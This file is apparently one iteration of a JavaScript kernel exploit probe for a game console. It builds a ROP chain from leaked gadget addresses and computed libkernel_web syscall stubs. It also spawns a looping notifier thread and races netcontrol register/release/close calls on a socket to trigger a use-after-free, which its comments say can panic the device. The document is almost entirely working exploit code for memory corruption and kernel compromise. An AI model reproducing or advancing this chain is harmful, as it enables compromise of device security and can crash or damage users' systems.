// probe97 — netcontrol diagnostics + race, corrected call form.
//
// probe95 analysis: every cmd 3 returned -1 and every cmd 7 returned -1, so
// the socket was never registered and the race never ran. probe94 ended with an
// unreleased `base` registration on ifindex 1; close() does not drop a slot's
// reference, so that slot stays pinned until reboot. Re-running without a full
// reboot fills ifp1's three slots and cmd 3 then returns 5 (EIO) forever.
//
// This probe first runs balanced diagnostics (wrapper form, stub form, global
// table), then starts one notifier thread and does six register -> sleep 1 ms ->
// release -> close rounds on fd 5. The diagnostics also clear/rotate slots, so
// the probe tolerates up to two stale slots but a full table still fails.
//
// REQUIRES A FULL CONSOLE REBOOT BEFORE RUNNING (not just a page reload).
//
// WARNING: the race rounds are the UAF experiment. They can panic/reboot the
// console. The helper thread loops the notifier forever and is never reaped.
const P97_IFINDEX = 1;
const P97_FD = 5;
const P97_ROUNDS = 6;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const w = (a, v) => write64(a, v);
  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  // Proven libkernel_web stubs (probe94 used these exact entry points).
  const SOCK = b + 0x1bb10; // syscall 97
  const NLC = b + 0x1d570; // syscall 99
  const THR = b + 0x1d470; // syscall 455

  const data = m(8); // cmd 3/7 argument: u32 fd
  const dummy = m(4); // cmd 0x20000010 readable buffer
  const ts = m(0x10);
  w(ts, 0);
  w(ts + 8, 1000000); // 1 ms

  // Helper thread: loop the notifier through the netcontrol stub.
  const st = m(0x800);
  const tl = m(0x40);
  const ct = m(8);
  const pt = m(8);
  const H = st + 0x400;
  let ci = 0;
  const e = (x) => {
    w(H + ci * 8, x);
    ci++;
  };
  const pr = (g, x) => {
    e(g);
    e(x);
  };
  pr(t.pop_rdi, P97_IFINDEX);
  pr(t.pop_rsi, 0x20000010);
  pr(t.pop_rdx, dummy);
  pr(t.pop_rcx, 4);
  e(NLC);
  e(t.pop_rsp);
  e(H); // loop forever

  const param = m(0x68);
  w(param, t.pop_rax); // consume the thr_new stack sentinel
  w(param + 0x10, st);
  w(param + 0x18, 0x400);
  w(param + 0x20, tl);
  w(param + 0x30, ct);
  w(param + 0x38, pt);

  const calls = [];
  const sock = () => calls.push({ address: SOCK, args: [2, 1, 0], tag: 'sock' });
  const regStub = (idx) => {
    w(data, P97_FD);
    calls.push({ address: NLC, args: [idx, 0x20000003, data, 8], tag: 'regS' + idx });
  };
  const relStub = (idx) => {
    w(data, P97_FD);
    calls.push({ address: NLC, args: [idx, 0x20000007, data, 8], tag: 'relS' + idx });
  };
  const regWrap = (idx) => {
    w(data, P97_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000003, data, 8, 0, 0], tag: 'regW' + idx });
  };
  const relWrap = (idx) => {
    w(data, P97_FD);
    calls.push({ rax: 99, address: t.syscall_wrapper, args: [idx, 0x20000007, data, 8, 0, 0], tag: 'relW' + idx });
  };
  const close5 = () => calls.push({ rax: 6, address: t.syscall_wrapper, args: [P97_FD, 0, 0, 0, 0, 0], tag: 'close' });
  const sleep = () => calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep' });

  // ---- Balanced diagnostics (no notifier thread running yet) ----
  sock(); // fd 5
  regWrap(P97_IFINDEX); // suspect form from probe95
  relWrap(P97_IFINDEX);
  regStub(P97_IFINDEX); // form that worked in probe94
  relStub(P97_IFINDEX);
  regStub(-1); // global table
  relStub(-1);

  // ---- Race: one notifier thread, six register/release/close rounds ----
  calls.push({ address: THR, args: [param, 0x68], tag: 'thr' });
  for (let k = 0; k < P97_ROUNDS; k++) {
    if (k > 0) sock(); // fd 5 was closed at the end of the previous round
    regStub(P97_IFINDEX);
    sleep();
    relStub(P97_IFINDEX);
    close5();
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
